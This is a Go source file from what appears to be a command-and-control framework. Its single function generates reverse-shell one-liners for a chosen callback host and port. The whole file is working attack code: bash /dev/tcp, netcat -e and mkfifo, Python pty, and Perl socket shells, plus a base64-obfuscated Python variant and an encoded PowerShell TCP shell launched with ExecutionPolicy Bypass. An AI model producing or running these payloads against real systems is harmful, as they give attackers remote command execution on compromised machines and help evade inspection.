package c2

import (
	"fmt"
	"strings"
)

// OnelinerKind selects the one-liner payload language/form. These target the
// tcp_reverse listener's classic shell mode: no binary needed on the target,
// just the interpreter the flavor relies on.
type OnelinerKind string

const (
	OnelinerBash       OnelinerKind = "bash"       // bash /dev/tcp reverse
	OnelinerNc         OnelinerKind = "nc"         // netcat -e
	OnelinerNcMkfifo   OnelinerKind = "nc_mkfifo"  // mkfifo two-way (nc without -e)
	OnelinerPython     OnelinerKind = "python"     // python socket + pty
	OnelinerPerl       OnelinerKind = "perl"       // perl socket
	OnelinerPowerShell OnelinerKind = "powershell" // PowerShell TCP client (IEX style)
)

// AllOnelinerKinds lists every supported kind (schema enums / validation).
func AllOnelinerKinds() []OnelinerKind {
	return []OnelinerKind{
		OnelinerBash, OnelinerNc, OnelinerNcMkfifo,
		OnelinerPython, OnelinerPerl, OnelinerPowerShell,
	}
}

// IsValidOnelinerKind reports whether k names a supported kind.
func IsValidOnelinerKind(k string) bool {
	k = strings.ToLower(strings.TrimSpace(k))
	for _, kind := range AllOnelinerKinds() {
		if string(kind) == k {
			return true
		}
	}
	return false
}

// OnelinerInput is the generation payload.
type OnelinerInput struct {
	Kind OnelinerKind
	Host string // callback address (IP/hostname) the target dials
	Port int    // listener port
}

// GenerateOneliner renders a single-line payload. Quoting hazards are avoided
// by base64/URL wrapping wherever nesting would bite.
func GenerateOneliner(in OnelinerInput) (string, error) {
	host := strings.TrimSpace(in.Host)
	if err := ValidateBeaconDialHost(host); err != nil {
		return "", err
	}
	if err := SafeBindPort(in.Port); err != nil {
		return "", err
	}
	switch in.Kind {
	case OnelinerBash:
		// wrapped in bash -c so zsh/sh parents still work: /dev/tcp is a
		// bash-only pseudo-device interpreted by the bash process itself
		return fmt.Sprintf(`bash -c 'bash -i >& /dev/tcp/%s/%d 0>&1'`, host, in.Port), nil

	case OnelinerNc:
		return fmt.Sprintf(`nc -e /bin/sh %s %d`, host, in.Port), nil

	case OnelinerNcMkfifo:
		// two-way via mkfifo — works with nc flavors lacking -e
		return fmt.Sprintf(
			`rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc %s %d >/tmp/f`,
			host, in.Port,
		), nil

	case OnelinerPython:
		// python -c quoting is a minefield: ship the payload base64-decoded
		py := fmt.Sprintf(
			`import socket,os,pty;s=socket.socket();s.connect(("%s",%d));[os.dup2(s.fileno(),x) for x in (0,1,2)];pty.spawn("/bin/sh")`,
			host, in.Port,
		)
		return fmt.Sprintf(
			`python3 -c "import base64,sys;exec(base64.b64decode('%s').decode())"`,
			b64StdEncode(py),
		), nil

	case OnelinerPerl:
		return fmt.Sprintf(
			`perl -e 'use Socket;$i="%s";$p=%d;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'`,
			host, in.Port,
		), nil

	case OnelinerPowerShell:
		ps := fmt.Sprintf(
			`$c=New-Object System.Net.Sockets.TcpClient('%s',%d);$s=$c.GetStream();[byte[]]$b=0..65535|%%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);$o=(iex $d 2>&1|Out-String);$o2=$o+'PS '+(pwd).Path+'> ';$by=([text.encoding]::ASCII).GetBytes($o2);$s.Write($by,0,$by.Length);$s.Flush()};$c.Close()`,
			host, in.Port,
		)
		return fmt.Sprintf(
			`powershell -NoProfile -ExecutionPolicy Bypass -EncodedCommand %s`,
			utf16LEBase64(ps),
		), nil
	}
	return "", fmt.Errorf("unsupported oneliner kind: %s", in.Kind)
}
